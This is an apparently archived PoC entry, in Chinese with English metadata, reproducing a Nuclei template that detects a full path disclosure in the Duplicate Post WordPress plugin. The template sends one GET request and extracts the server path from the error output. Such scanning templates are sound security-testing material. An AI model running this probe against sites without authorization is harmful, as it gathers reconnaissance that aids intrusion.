---
title: 'wp-duplicate-post-fpd: Duplicate Post - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp-duplicate-post-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duplicate-post-fpd.yaml
biupoc_url: https://poc.biu.life/ti/mFmwzYBtFlU22fkHzrU0Z6KWfMEXjEjIg6o9syuSIpefK64Y4HzNyfV8y5ZnhWy4tg_RyTITl5LcpTplDUFR_8EDzixEz56cqvgFTA
references:
- https://pentest-tools.com/vulnerabilities-exploits/duplicate-post-full-path-disclosure_28523
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/922d052d4dc42d407e8f671b89cdc0e27ada6e78
---

# wp-duplicate-post-fpd: Duplicate Post - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mFmwzYBtFlU22fkHzrU0Z6KWfMEXjEjIg6o9syuSIpefK64Y4HzNyfV8y5ZnhWy4tg_RyTITl5LcpTplDUFR_8EDzixEz56cqvgFTA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-duplicate-post-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Duplicate Post WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-duplicate-post-fpd

info:
  name: Duplicate Post - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Duplicate Post WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/duplicate-post/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/duplicate-post/"
  tags: debug,wordpress,wp,wp-plugin,duplicate-post,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/duplicate-post/duplicate-post.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "wp-content/plugins/duplicate-post/duplicate-post.php")'
        condition: and

    extractors:
      - type: regex
        name: disclosed-path
        group: 0
        regex:
          - '([A-Za-z]:\\[^\s<>"]+|/[^\s<>"]+)wp-content/plugins/duplicate-post/duplicate-post\.php'
# digest: 490a0046304402204feac2e4c45d4c3b9b3543931ea2c5ce718607b8b83032cf415d56ba2bf1829f0220208bc0c9b195cadbd272ca342fe1e049e1d656f05dbe3e0ace0a16f6fa002463:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-duplicate-post-fpd-duplicate-post-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-duplicate-post-fpd-duplicate-post-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-duplicate-post-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/duplicate-post-full-path-disclosure_28523
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/922d052d4dc42d407e8f671b89cdc0e27ada6e78
